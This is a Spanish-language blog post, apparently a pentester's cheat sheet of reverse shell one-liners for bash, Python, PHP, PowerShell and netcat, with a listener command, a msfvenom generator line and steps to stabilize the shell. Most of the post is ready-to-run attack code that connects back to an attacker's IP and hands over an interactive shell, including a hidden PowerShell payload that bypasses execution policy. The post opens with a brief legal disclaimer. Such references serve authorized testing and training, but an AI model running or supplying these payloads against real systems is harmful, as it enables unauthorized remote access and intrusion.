---
title: "Reverse shell cheatsheet: los que realmente uso, por lenguaje"
description: "Reverse shells en bash, Python, PHP, netcat y PowerShell — las variantes que funcionan de verdad en los entornos que me encuentro, no la lista completa de opciones teóricas."
slug: "reverse-shell-cheatsheet"
category: "Pentesting"
tags: ["reverse shell", "pentesting", "post-explotación"]
date: "2026-10-07"
level: "Principiante"
---

## Por qué no memorizo la lista entera

Hay listas con decenas de variantes de reverse shell por lenguaje, y en la práctica uso un puñado que cubren el 95% de los casos. El resto son variaciones para entornos muy específicos que consulto solo cuando la opción estándar falla por algo del entorno (falta un intérprete, hay un firewall raro, etc.).

> Para máquinas propias o con autorización explícita. Ejecutar esto contra un sistema sin permiso es ilegal.

## El listener, siempre igual

Antes de cualquier reverse shell, el listener en tu máquina:

```bash
nc -lvnp 4444
```

## Bash

La más simple cuando el objetivo tiene bash disponible:

```bash
bash -i >& /dev/tcp/<tu-ip>/4444 0>&1
```

Si esta falla porque `/dev/tcp` no está disponible (pasa en algunos shells restringidos), la alternativa con named pipe:

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <tu-ip> 4444 >/tmp/f
```

## Python

Casi cualquier sistema Linux tiene Python instalado, lo que la hace muy fiable:

```bash
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<tu-ip>",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

Si el sistema solo tiene Python 2 (cada vez menos común, pero pasa en sistemas antiguos), la sintaxis del `print` y algunos módulos cambian ligeramente — vale la pena confirmar la versión con `python --version` o `python2 --version` antes de asumir cuál está disponible.

## PHP

Útil cuando has subido un webshell o encontrado un endpoint que ejecuta PHP:

```php
php -r '$sock=fsockopen("<tu-ip>",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
```

## PowerShell (Windows)

La que más uso en objetivos Windows:

```powershell
powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient("<tu-ip>",4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```

Es larga y poco práctica de escribir a mano — normalmente la genero con `msfvenom` o la copio de una referencia guardada, no la memorizo.

```bash
msfvenom -p cmd/windows/reverse_powershell lhost=<tu-ip> lport=4444 -f raw
```

## netcat (si el objetivo lo tiene)

```bash
nc -e /bin/sh <tu-ip> 4444
```

Muchas versiones modernas de netcat quitan `-e` por defecto (razón de seguridad), así que no doy por hecho que va a funcionar sin comprobarlo primero.

## Lo que hago justo después de conseguir la shell

Casi siempre la shell inicial es limitada (sin autocompletado, sin control de señales tipo Ctrl+C). Lo primero que hago para estabilizarla en Linux:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Y después, `Ctrl+Z` en mi terminal, `stty raw -echo; fg`, y `export TERM=xterm` dentro de la shell — el proceso estándar para pasar de una shell básica a algo utilizable de verdad, con historial y control de señales.

## Por qué tener esto a mano importa

En el momento de conseguir ejecución de código en un objetivo no quieres estar buscando sintaxis en Google. Tener estas variantes ya probadas y guardadas (en un `.txt` local o similar) ahorra justo el tiempo que no quieres perder cuando la ventana de oportunidad puede cerrarse rápido.